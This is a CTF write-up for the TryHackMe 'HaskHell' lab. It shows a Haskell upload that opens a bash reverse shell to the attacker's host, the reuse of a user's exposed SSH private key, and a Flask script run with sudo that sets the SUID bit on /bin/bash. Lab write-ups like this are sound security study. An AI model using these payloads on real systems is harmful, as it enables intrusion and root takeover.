---
title: haskhell
---
{% raw %}

# HaskHell Writeup TryHackMe

<script src="https://tryhackme.com/badge/t/e8461900c0f93514be45432d2b0c91d066f766fa08efd9e15fb81297cda70df69d48b18d22a92f32987a53c1733e3ca4?theme=dark"></script>

[Room Link](https://tryhackme.com/room/haskhell) | [Back to index](https://whitecapp.github.io/Wcap/writeups/)

## 0 Overview

This room covers exploiting a web app that compiles and runs uploaded Haskell files to achieve remote code execution, pivoting to another user via exposed SSH credentials, and escalating to root by abusing a sudo-permitted binary to set the SUID bit on a shell.

## 1 Services Enumeration

```bash
sudo nmap -sS -sC -sV -oN nmap.txt haskhell.thm
```

```bash
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 1d:f3:53:f7:6d:5b:a1:d4:84:51:0d:dd:66:40:4d:90 (RSA)
|   256 26:7c:bd:33:8f:bf:09:ac:9e:e3:d3:0a:c3:34:bc:14 (ECDSA)
|_  256 d5:fb:55:a0:fd:e8:e1:ab:9e:46:af:b8:71:90:00:26 (ED25519)
5001/tcp open  http    Gunicorn 19.7.1
|_http-server-header: gunicorn/19.7.1
|_http-title: Homepage
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

## 2 Foothold

Port `5001` runs a `Gunicorn 19.7.1` (python) web-app, which does not appear to be vulnerable to any interesting exploit. 

![](images/2026-12-23_14-28.png)

The page content does not contain anything useful, except for http://haskhell.thm:5001/homework1 where it is stated that "*Only Haskell files are accepted for uploads. Learned that one the hard way last semester... Your file will be compiled and ran and all output will be piped to a file under the uploads directory.*"

`dirsearch -u http://haskhell.thm/` returns the following output:

```bash
200   237B   http://haskhell.thm:5001/submit
200   131B   http://haskhell.thm:5001/uploads/affwp-debug.log
```

The `submit` page allow to upload an arbitrary *Haskell* file (`.hs`). After the upload you get redirected to http://haskhell.thm:5001/<uploaded_filename>.hs where the output of the script is shown.

After starting a netcat listener (`nc -lvnp 4444`) I uploaded `shell.hs` with the following content:

```hs
import System.Process (callCommand)

main :: IO ()
main = callCommand "nohup /bin/bash -c '/bin/bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1'"
```

Thus I obtained a reverse shell as user `flask`:

![](images/2026-12-23_14-38.png)

## 3 Privilege Escalation

### 3.1 From flask to prof

The first thing I did was search for other users on the system:

![](images/2026-12-23_14-43.png)

So I was able to cds into `/home/prof/.ssh/`: there I found an `authorized_keys` file written and a rsa private key which I downloaded and used to ssh into the machine as prof.

![](images/2026-12-23_14-47.png)

Now I was able to read `user.txt` flag:

![](images/2026-12-23_14-49.png)

### 3.2 From prof to root

`sudo -l` returned the following output:

![](images/2026-12-23_14-52.png)

*Flask* is a python web framework that serves python web pages. After running `/usr/bin/flask run` I got error "*Error: Could not locate Flask application. You did not provide the FLASK_APP environment variable.*"

The idea here is to create a custom script which set the suid bit to `/bin/bash`: firstly I created the `/tmp/exploit.py` script:

```python
from flask import Flask
import subprocess

app = Flask(__name__)

@app.route("/")
def hello_world():
    p = subprocess.run(["chmod", "4777", "/bin/bash"])
    return p.stdout
```

Then I did the following:

```bash
# on haskhell host
export FLASK_APP=/tmp/exploit.py # set the required env variable
sudo /usr/bin/flask run # this will open port 5000 locally

# on your host
ssh -L 1234:localhost:5000 prof@haskhell.thm -i id_rsa # forward port 5000 to local port 1234
```

At this point, after opening on your browser http://localhost:1234 (which triggers the execution of `exploit.py`), you should have suid bit set on `/bin/bash`:

![](images/2026-12-23_15-03.png)

{% endraw %}
